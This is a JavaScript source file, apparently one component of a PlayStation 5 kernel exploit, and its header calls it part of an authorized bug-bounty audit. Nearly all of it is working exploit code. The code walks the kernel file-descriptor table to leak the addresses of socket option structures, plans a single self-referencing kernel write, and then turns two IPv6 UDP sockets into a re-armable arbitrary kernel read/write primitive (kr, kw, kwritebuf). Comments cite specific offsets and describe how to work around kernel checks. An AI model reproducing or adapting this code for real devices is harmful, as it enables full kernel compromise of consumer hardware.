// pktopts_rw.js — DURABLE master/slave kernel R/W over IPv6 IPV6_PKTINFO.
// Standalone helper, NEVER touches dce_cap62.js. Runs in poc_main (native_syscall WORKS there,
// boot.js ≈L457: "runs from the same clean context the capture passes used, so native_syscall works
// here (it does not inside poc_run)"). Authorized Sony HackerOne PS5 14.00 audit. Static RE on
// 14.22/kernel.elf (unslid base 0xffffffff80210000; running slide 0xB62C8F0).
//
// ============================================================================================
// WHAT THIS GIVES YOU
// ============================================================================================
//   After ONE kernel write (`master->ip6po_pktinfo = &slave->ip6po_pktinfo`), two UDP6 sockets
//   become a re-armable arbitrary kernel R/W driven purely from userland syscalls:
//     - setsockopt(master, IPV6_PKTINFO, [target_ptr, 0×12]) re-points slave->ip6po_pktinfo = target.
//     - getsockopt(slave, IPV6_PKTINFO) copies 20 bytes OUT of  *target  (arbitrary READ).
//     - setsockopt(slave, IPV6_PKTINFO, data20)  copies 20 bytes INTO *target  (arbitrary WRITE).
//   No further GPU-DMA / fire is needed once the single self-reference write has landed.
//
// ============================================================================================
// KERNEL OFFSETS (all instruction-confirmed; cited)
// ============================================================================================
//   socket+0x18  = so_pcb (inpcb)                         — fd-audit-sony-custom.md ("f_data/vnode @ fp+0x18")
//   inpcb+0x120  = in6p_outputopts (pktopts)              — ip6_pcbopt `mov %r12,0x120(%r13)` @0x80841184
//   pktopts+0x10 = ip6po_pktinfo (ptr to 20-byte in6_pktinfo) — PKTINFO handler `mov 0x10(%rcx),%rdi` @0x80841ca6
//   len must be 0x14 (=sizeof in6_pktinfo)                — `cmp $0x14,%edx` @0x80841c98
//   ipi6_addr[0]==0xFF  -> EINVAL (IN6_IS_ADDR_MULTICAST) — `cmpb $0xff,(%rsi)` @0x80841d07   (LANDMINE 1)
//   existing-set + all-zero new content -> clears/frees   — @0x80841caf..cca                 (LANDMINE 2)
//   PKTINFO set path: NO priv / NO prison check           — review-unjail-2026-12-17.md §3a (reachable while jailed)
//
//   fd-table walk (to LEAK the two pktopts kaddrs), all from fd_core_decomp.c / fd-audit-sony-custom.md:
//     proc    = *(td + 0x08)                     // td_proc   (fdesc_fget_checked_file: a1[1])
//     p_fd    = *(proc + 0x48)                   // proc->p_fd (= *(td[1]+72))
//     fdt     = *(p_fd + 0x00)                   // filedesc->fd_files (fdescenttbl*)
//     fp      = *(fdt + 0x08 + 0x30*fd)          // filedescent.fde_file (48-byte entries, fp at entry+8)
//     socket  = *(fp + 0x18)                     // file->f_data
//     inpcb   = *(socket + 0x18)                 // so_pcb
//     pktopts = *(inpcb + 0x120)                 // in6p_outputopts
//     slot    =   pktopts + 0x10                 // &ip6po_pktinfo  (the cross-reference target/value)
//
// ============================================================================================
// REQUIRED ORDERING  (spec §4 "Ordering", review §3c — do these in THIS sequence)
// ============================================================================================
//   1.  Create master + slave UDP6 sockets and set IPV6_PKTINFO on EACH
//         -> allocates inpcb+0x120 (pktopts) and pktopts+0x10 (ip6po_pktinfo) for both.
//         `pktopts_create_pair()`  (or adopt fds a static poc_run batch already made: `pktopts_adopt`).
//   2.  LEAK the TWO kaddrs via the already-live arbitrary READ (read64 / FontFace display leak):
//         (A) master_pktopts = *(master_inpcb + 0x120)   -> DST of the one-shot write
//         (B) slave_pktopts  = *(slave_inpcb  + 0x120)   -> &slave_pktopts+0x10 is the VALUE written
//         `pktopts_leak_socket(td, fd)` walks the fd table above. Needs `td` (see TODO-LEAK below).
//   3.  THE SINGLE SELF-REFERENCE WRITE (the only kernel WRITE this whole scheme needs):
//         *(master_pktopts + 0x10) = (slave_pktopts + 0x10)
//         i.e. master->ip6po_pktinfo = &slave->ip6po_pktinfo.
//         This ONE 8-byte kernel write is performed by dce_cap62.js's fire / GPU-DMA machinery
//         (owned by EpilogueBodyImpl) — NOT by this file (poc_main has only arbitrary READ; the
//         general GPU arbitrary-WRITE landing is "unsolved" per dce_cap62 PCBWRITE). Use
//         `pktopts_plan_oneshot(leak)` -> {dst, val} to get the exact (address, value) pair; the
//         fire writes `val` to `dst` as one dependent store gadget (or a static poc_run store_abs).
//   4.  `pktopts_install(master_fd, slave_fd, leak)` — records state; `kr`/`kw` are now re-armable.
//
// ============================================================================================
// THE TWO KADDRS THAT MUST BE LEAKED (step 2)
// ============================================================================================
//   master_pktopts  (so the one-shot writes INTO master_pktopts+0x10)
//   slave_pktopts   (so the one-shot writes the VALUE  slave_pktopts+0x10)
//   Both are derived here by `pktopts_leak_socket` from the fd walk; the only unknown it consumes is:
//
//   TODO-LEAK (curthread `td`): the fd walk starts at td (curthread). The cap-62 fire body ALREADY
//   holds curthread (it resolves ucred = *(td+0x140); review Correction B keeps r13=TD live). dce_cap62
//   must stash that td kaddr where poc_main can read it (e.g. a store_abs DIAG slot, or localStorage),
//   and pass it to `pktopts_bringup(td)`. It is NOT statically derivable (per-boot, KASLR-slid heap).
//   If you prefer, resolve td from a kernel global instead (allproc/pcpu) via read64 and feed it in.
//
// ============================================================================================
// INTEGRATION POINTS (what dce_cap62.js / poc_main must call, and in what pass)
// ============================================================================================
//   - dce_cap62.js must `load_script('src/poc/pktopts_rw.js')` (alongside its own load) so these
//     globals exist, OR the operator concatenates this file. This file defines NO poc_main/poc_run.
//   - Pass ownership of the single self-ref write stays with the FIRE pass (poc_run / GPU-DMA), because
//     that pass runs BEFORE poc_main and is the only one with a kernel WRITE. Two equivalent shapes:
//       (i)  bake it into the cap-62 kernel-ROP body: after the body's ucred edits, add one store
//            `*(master_pktopts+0x10) = slave_pktopts+0x10`. Requires the fds+pktopts known pre-fire
//            (create the sockets in a static poc_run socket() batch — RWBUILD milestone 1 proved that —
//            then `pktopts_adopt(master_fd, slave_fd)` in poc_main instead of `pktopts_create_pair`).
//       (ii) a dedicated static poc_run "self-reference" batch that walks fd->...->pktopts+0x10 for
//            both fds with dependent load gadgets and stores slave_slot into [master_slot] (review §3c).
//   - poc_main (this file's home): `pktopts_bringup(td)` -> create/adopt + leak + plan; the fire does
//     the write; then `pktopts_install(...)`; then `kr`/`kw` freely. `pktopts_selftest()` proves it.
//
// ============================================================================================
// LANDMINES ENFORCED BELOW
// ============================================================================================
//   L1 (multicast byte): the FIRST byte of any 20-byte setsockopt payload must be != 0xFF.
//      - re-point (master set): first byte = target&0xFF. We require `target` 8-byte aligned, so the
//        low byte is in {00,08,..,F8} and NEVER 0xFF. kr/kw align automatically.
//      - data write (slave set): first byte = the written value's low byte. kw read-modify-writes a
//        20-byte window and, if the window's first byte would be 0xFF, slides the window base down by
//        8 (preserving originals). If STILL 0xFF it throws PKTOPTS_WRITE_MULTICAST (astronomically rare).
//   L2 (all-zero free): an all-zero 20-byte slave write with ip6po_pktinfo already set FREES the buffer
//      and NULLs the pointer. kw refuses an all-zero window (PKTOPTS_WRITE_ALLZERO). Pointer slots are
//      never zero in practice; kw preserves the 12 non-target bytes so this only trips on a truly-zero
//      span written with value 0.

//#region constants
const IPPROTO_IPV6 = 41;
const IPV6_PKTINFO = 46;
const IN6_PKTINFO_LEN = 20;

const PK_SO_PCB = 0x18n;          // socket -> inpcb
const PK_INP_OUTPUTOPTS = 0x120n; // inpcb  -> pktopts
const PK_IP6PO_PKTINFO = 0x10n;   // pktopts-> ip6po_pktinfo (the cross-reference slot)

const PK_TD_PROC = 0x08n;         // td    -> proc
const PK_PROC_PFD = 0x48n;        // proc  -> p_fd (filedesc)
const PK_FILEDESC_FDT = 0x00n;    // filedesc -> fd_files (fdescenttbl)
const PK_FDT_ENTRY0 = 0x08n;      // fdt base -> first entry
const PK_FDT_STRIDE = 0x30n;      // 48-byte filedescent entries
const PK_FDE_FILE = 0x00n;        // entry -> fde_file  (fp read at fdt+8+0x30*fd, i.e. entry+0)
const PK_FILE_FDATA = 0x18n;      // file  -> f_data (socket)
//#endregion

//#region syscall (capture-retry wrapper; mirrors archive/dce_f7errno.js)
// native_call runs a 3-pass stable-rsp capture; the capture precedes the real syscall, so the
// capture-phase errors below are thrown BEFORE any side effect and are safe to retry.
function pk_capture_retryable(msg) { return /NATIVE_RETURN_ADDRESS|STACK_CAPTURE|STACK_UNSTABLE/.test(msg); }
function pk_sc(id, args) {
  for (let i = 0; i < 16; i++) {
    try { return Number(native_syscall(id, args || [])); }
    catch (e) { if (!pk_capture_retryable(String((e && e.message) || e))) throw e; }
  }
  throw new Error('PKTOPTS_CAPTURE_RETRY_EXHAUSTED');
}
function pk_errno() {
  try {
    const fn = native_context && native_context.targets && native_context.targets.errno_fn;
    if (!fn) return -1;
    let ep;
    for (let i = 0; i < 16; i++) {
      try { ep = native_call(fn, []); break; }
      catch (e) { if (!pk_capture_retryable(String((e && e.message) || e))) throw e; if (i === 15) return -1; }
    }
    const epn = typeof ep === 'bigint' ? Number(ep) : ep;
    if (!epn || epn <= 0x1000) return -1;
    return read_uint32(read_memory(epn, 4, 'PK_ERRNO'), 0);
  } catch (e) { return -1; }
}
//#endregion

//#region module state
// pktopts_rw_state = { master, slave, master_opt(20), slave_opt(20), slave_out(20), outlen(4),
//                      master_pktopts?, slave_pktopts? }
let pktopts_rw_state = null;

function pk_require_state() {
  if (!pktopts_rw_state) throw new Error('PKTOPTS_NOT_INSTALLED (call pktopts_install after the self-ref write)');
  return pktopts_rw_state;
}
//#endregion

//#region (a)+(b) create sockets, allocate pktopts
// Create one AF_INET6 SOCK_DGRAM socket. Returns the fd (>=0) or throws with errno.
function pktopts_new_udp6() {
  const fd = pk_sc(SYSCALL.socket, [AF_INET6, SOCK_DGRAM, 0]);
  if (fd < 0) throw new Error('PKTOPTS_SOCKET errno=' + pk_errno());
  return fd;
}

// (b) Set IPV6_PKTINFO on `fd` -> allocates inpcb+0x120 (pktopts) and pktopts+0x10 (ip6po_pktinfo, a
// fresh 20-byte in6_pktinfo). Payload byte0 != 0xFF (L1) and non-zero (first set has nothing to free,
// but keep it non-zero for uniformity). Reuses a scratch buffer if given, else mallocs one.
function pktopts_alloc(fd, scratch) {
  const buf = scratch || malloc(IN6_PKTINFO_LEN);
  // ipi6_addr = 01 00..00 (byte0=0x01, not multicast), ipi6_ifindex = 0
  write8(buf, 0x01);
  for (let o = 1; o < IN6_PKTINFO_LEN; o++) write8(buf + o, 0);
  const r = pk_sc(SYSCALL.setsockopt, [fd, IPPROTO_IPV6, IPV6_PKTINFO, buf, IN6_PKTINFO_LEN]);
  if (r !== 0) throw new Error('PKTOPTS_ALLOC setsockopt(IPV6_PKTINFO) errno=' + pk_errno());
  return fd;
}

// (a)+(b): create BOTH sockets and allocate pktopts on each. Returns { master, slave }.
function pktopts_create_pair() {
  const master = pktopts_new_udp6();
  const slave = pktopts_new_udp6();
  pktopts_alloc(master);
  pktopts_alloc(slave);
  beacon('PKRW', 'created master=' + master + ' slave=' + slave + ' (IPV6_PKTINFO allocated on both)');
  flush_beacons();
  return { master, slave };
}

// Adopt fds a static poc_run batch already created (integration shape (i)/(ii)); (re)ensure PKTINFO
// is allocated so the pktopts chain exists before the leak.
function pktopts_adopt(master, slave, already_allocated) {
  if (!already_allocated) { pktopts_alloc(master); pktopts_alloc(slave); }
  return { master, slave };
}
//#endregion

//#region (b-leak) walk fd table -> the socket's pktopts kaddr
// GIVEN curthread `td` (TODO-LEAK input), resolve the full chain for one fd.
// Returns { fp, socket, inpcb, pktopts, ip6po_slot } (all BigInt kaddrs).
function pktopts_leak_socket(td, fd) {
  const tdv = to_bigint(td);
  if ((tdv >> 48n) !== 0xffffn) throw new Error('PKTOPTS_LEAK bad td=0x' + tdv.toString(16) + ' (not a kernel ptr)');
  const proc = read64(tdv + PK_TD_PROC);
  const p_fd = read64(proc + PK_PROC_PFD);
  const fdt = read64(p_fd + PK_FILEDESC_FDT);
  const fp = read64(fdt + PK_FDT_ENTRY0 + PK_FDT_STRIDE * BigInt(fd) + PK_FDE_FILE);
  if ((fp >> 48n) !== 0xffffn) throw new Error('PKTOPTS_LEAK bad fp for fd=' + fd + ' =0x' + fp.toString(16));
  const socket = read64(fp + PK_FILE_FDATA);
  const inpcb = read64(socket + PK_SO_PCB);
  const pktopts = read64(inpcb + PK_INP_OUTPUTOPTS);
  if (pktopts === 0n) throw new Error('PKTOPTS_LEAK fd=' + fd + ' has NULL pktopts (call pktopts_alloc first)');
  const ip6po_slot = pktopts + PK_IP6PO_PKTINFO;
  return { fp, socket, inpcb, pktopts, ip6po_slot };
}

// Leak BOTH sockets' pktopts in one call. Returns the full leak record used by pktopts_plan_oneshot.
function pktopts_leak(td, master, slave) {
  const m = pktopts_leak_socket(td, master);
  const s = pktopts_leak_socket(td, slave);
  beacon('PKRW', 'leak master_pktopts=0x' + (m.pktopts & 0xffffffffffffn).toString(16) +
    ' slave_pktopts=0x' + (s.pktopts & 0xffffffffffffn).toString(16));
  flush_beacons();
  return {
    master, slave,
    master_inpcb: m.inpcb, master_pktopts: m.pktopts, master_ip6po_slot: m.ip6po_slot,
    slave_inpcb: s.inpcb, slave_pktopts: s.pktopts, slave_ip6po_slot: s.ip6po_slot,
  };
}
//#endregion

//#region (step 3) plan the single self-reference write (performed by the FIRE, not here)
// Returns { dst, val }: the fire/GPU-DMA must do  *dst = val, i.e.
//   *(master_pktopts+0x10) = (slave_pktopts+0x10)   ==   master->ip6po_pktinfo = &slave->ip6po_pktinfo
function pktopts_plan_oneshot(leak) {
  if (!leak || !leak.master_ip6po_slot || !leak.slave_ip6po_slot) throw new Error('PKTOPTS_PLAN missing leak kaddrs');
  const dst = to_bigint(leak.master_ip6po_slot);   // &master->ip6po_pktinfo
  const val = to_bigint(leak.slave_ip6po_slot);     // &slave->ip6po_pktinfo
  beacon('PKRW', 'ONE-SHOT self-ref: *[0x' + (dst & 0xffffffffffffn).toString(16) + '] = 0x' +
    (val & 0xffffffffffffn).toString(16) + ' (fire/GPU-DMA performs this single 8-byte kwrite)');
  flush_beacons();
  return { dst, val };
}
//#endregion

//#region (step 4) install state + low-level IPV6_PKTINFO get/set dance
function pktopts_install(master, slave, leak) {
  pktopts_rw_state = {
    master, slave,
    master_opt: malloc(IN6_PKTINFO_LEN),  // master re-point payload (persistent, reused)
    slave_opt: malloc(IN6_PKTINFO_LEN),   // slave write payload
    slave_out: malloc(IN6_PKTINFO_LEN),   // slave read output
    outlen: malloc(4),                    // getsockopt optlen (in/out)
    master_pktopts: leak ? to_bigint(leak.master_pktopts) : 0n,
    slave_pktopts: leak ? to_bigint(leak.slave_pktopts) : 0n,
  };
  return pktopts_rw_state;
}

// Re-point slave->ip6po_pktinfo = target, by overwriting *(master->ip6po_pktinfo).
// target MUST be 8-byte aligned so the payload byte0 (=target&0xFF) is never 0xFF (L1).
function pk_set_slave_target(target) {
  const st = pk_require_state();
  const t = to_bigint(target);
  if (t & 0x7n) throw new Error('PKTOPTS_TARGET_UNALIGNED 0x' + t.toString(16));
  // payload = [ target (8 bytes) | 0 x 12 ]; the 12 zero bytes land in slave_pktopts+0x18..0x24
  // (ip6po_nexthop/nhinfo region) — benign clear. byte0 = low(target) in {00..F8}, never 0xFF.
  write64(st.master_opt, t);
  write64(st.master_opt + 8, 0n);
  write32(st.master_opt + 16, 0);
  const r = pk_sc(SYSCALL.setsockopt, [st.master, IPPROTO_IPV6, IPV6_PKTINFO, st.master_opt, IN6_PKTINFO_LEN]);
  if (r !== 0) throw new Error('PKTOPTS_REPOINT setsockopt(master) errno=' + pk_errno() + ' target=0x' + t.toString(16));
}

// Read the 20 bytes slave currently points at (slave must already be pointed via pk_set_slave_target).
function pk_slave_get20() {
  const st = pk_require_state();
  write32(st.outlen, IN6_PKTINFO_LEN);
  const r = pk_sc(SYSCALL.getsockopt, [st.slave, IPPROTO_IPV6, IPV6_PKTINFO, st.slave_out, st.outlen]);
  if (r !== 0) throw new Error('PKTOPTS_GET getsockopt(slave) errno=' + pk_errno());
  return read_buffer(st.slave_out, IN6_PKTINFO_LEN);   // GPU-leak read of the copyout (proven coherent)
}

// Write 20 bytes to where slave currently points. `bytes20` is a Uint8Array/array of length 20.
// Enforces L1 (byte0 != 0xFF) and L2 (not all-zero).
function pk_slave_set20(bytes20) {
  const st = pk_require_state();
  if (bytes20.length !== IN6_PKTINFO_LEN) throw new Error('PKTOPTS_SET bad length ' + bytes20.length);
  if ((bytes20[0] & 0xff) === 0xff) throw new Error('PKTOPTS_WRITE_MULTICAST byte0==0xFF (L1)');
  let nz = false; for (let i = 0; i < IN6_PKTINFO_LEN; i++) if (bytes20[i] & 0xff) { nz = true; break; }
  if (!nz) throw new Error('PKTOPTS_WRITE_ALLZERO would free ip6po_pktinfo (L2)');
  write_buffer(st.slave_opt, bytes20);
  const r = pk_sc(SYSCALL.setsockopt, [st.slave, IPPROTO_IPV6, IPV6_PKTINFO, st.slave_opt, IN6_PKTINFO_LEN]);
  if (r !== 0) throw new Error('PKTOPTS_SET setsockopt(slave) errno=' + pk_errno());
}
//#endregion

//#region (c) kr / kw — re-armable arbitrary kernel R/W
// Read `len` bytes from kernel `addr`. Each 8-aligned window re-points slave then getsockopt-reads 20.
function kreadbuf(addr, len) {
  pk_require_state();
  const out = new Uint8Array(len);
  let a = to_bigint(addr);
  let got = 0;
  while (got < len) {
    const base = a & ~0x7n;                 // 8-align down (keeps re-point byte0 safe, L1)
    const skip = Number(a - base);          // 0..7
    pk_set_slave_target(base);
    const win = pk_slave_get20();           // 20 bytes at base
    const take = Math.min(IN6_PKTINFO_LEN - skip, len - got);
    for (let i = 0; i < take; i++) out[got + i] = win[skip + i];
    got += take;
    a += BigInt(take);
  }
  return out;
}

// Read one 8-byte qword at kernel `addr` (BigInt).
function kr(addr) {
  const b = kreadbuf(addr, 8);
  let v = 0n;
  for (let i = 7; i >= 0; i--) v = (v << 8n) | BigInt(b[i] & 0xff);
  return v;
}

// Internal: write `v` (qword) at offset `valoff` within a 20-byte window based at 8-aligned `base`,
// preserving every other byte (read-modify-write). One re-point serves both the preserve-read and the
// write (slave stays pointed at base). Throws on L1/L2.
function pk_write_window(base, valoff, v) {
  pk_set_slave_target(base);
  const win = pk_slave_get20();             // preserve current bytes at base
  const vv = BigInt.asUintN(64, to_bigint(v));
  for (let i = 0; i < 8; i++) win[valoff + i] = Number((vv >> BigInt(8 * i)) & 0xffn);
  pk_slave_set20(win);                      // writes 20 bytes to base; enforces L1/L2
}

// Write one 8-byte qword `val` at kernel `addr` (must be 8-byte aligned).
// Primary window = [addr..addr+20), val at offset 0. If val's low byte is 0xFF (would make the
// payload byte0==0xFF, L1), slide the window base down by 8 and place val at offset 8 (the preserved
// originals at addr-8 then supply byte0). For byte-granular writes use kwritebuf.
function kw(addr, val) {
  pk_require_state();
  const a = to_bigint(addr);
  if (a & 0x7n) throw new Error('PKTOPTS_KW_UNALIGNED 0x' + a.toString(16) + ' (use kwritebuf for byte granularity)');
  const v = BigInt.asUintN(64, to_bigint(val));
  if (Number(v & 0xffn) !== 0xff) { pk_write_window(a, 0, v); return; }
  // L1 dodge: base = addr-8 (still 8-aligned); byte0 becomes the preserved original at addr-8.
  pk_write_window(a - 8n, 8, v);            // pk_slave_set20 throws PKTOPTS_WRITE_MULTICAST if that too is 0xFF
}

// Write an arbitrary byte buffer at kernel `addr` (any alignment). Reads the covering 8-aligned span,
// patches, and writes it back qword-by-qword via kw (each qword gets its own L1/L2-safe window).
function kwritebuf(addr, bytes) {
  pk_require_state();
  const a0 = to_bigint(addr);
  const start = a0 & ~0x7n;
  const end = (a0 + BigInt(bytes.length) + 7n) & ~0x7n;
  const span = Number(end - start);
  const cur = kreadbuf(start, span);        // preserve
  const base = Number(a0 - start);
  for (let i = 0; i < bytes.length; i++) cur[base + i] = bytes[i] & 0xff;
  for (let off = 0; off < span; off += 8) {
    let v = 0n;
    for (let i = 7; i >= 0; i--) v = (v << 8n) | BigInt(cur[off + i] & 0xff);
    kw(start + BigInt(off), v);
  }
}
//#endregion

//#region orchestration + self-test
// poc_main entry: do steps 1+2+3-plan. Returns { master, slave, leak, plan }. The caller (dce_cap62
// fire) must then perform plan.dst/plan.val as the single self-ref kwrite, and finally call
// pktopts_install(r.master, r.slave, r.leak). `td` is the TODO-LEAK curthread (see header).
// If sockets came from a static poc_run batch, pass { adopt:[master,slave] } in opts.
function pktopts_bringup(td, opts) {
  opts = opts || {};
  const pair = opts.adopt ? pktopts_adopt(opts.adopt[0], opts.adopt[1], opts.allocated) : pktopts_create_pair();
  const leak = pktopts_leak(td, pair.master, pair.slave);
  const plan = pktopts_plan_oneshot(leak);
  return { master: pair.master, slave: pair.slave, leak, plan };
}

// Prove the self-reference landed and the R/W is live: read back master->ip6po_pktinfo via kr; it must
// equal &slave->ip6po_pktinfo (= slave_pktopts+0x10). Requires pktopts_install with the leak record.
function pktopts_selftest() {
  const st = pk_require_state();
  if (!st.master_pktopts || !st.slave_pktopts) {
    beacon('PKRW', 'selftest skipped (no leak kaddrs in install)'); flush_beacons(); return false;
  }
  const want = st.slave_pktopts + PK_IP6PO_PKTINFO;
  const got = kr(st.master_pktopts + PK_IP6PO_PKTINFO);
  const ok = got === want;
  beacon('PKRW', 'SELFTEST master->ip6po_pktinfo=0x' + (got & 0xffffffffffffn).toString(16) +
    ' want=0x' + (want & 0xffffffffffffn).toString(16) + ' => ' + (ok ? 'DURABLE kR/W LIVE' : 'SELF-REF NOT LANDED'));
  flush_beacons();
  return ok;
}
//#endregion
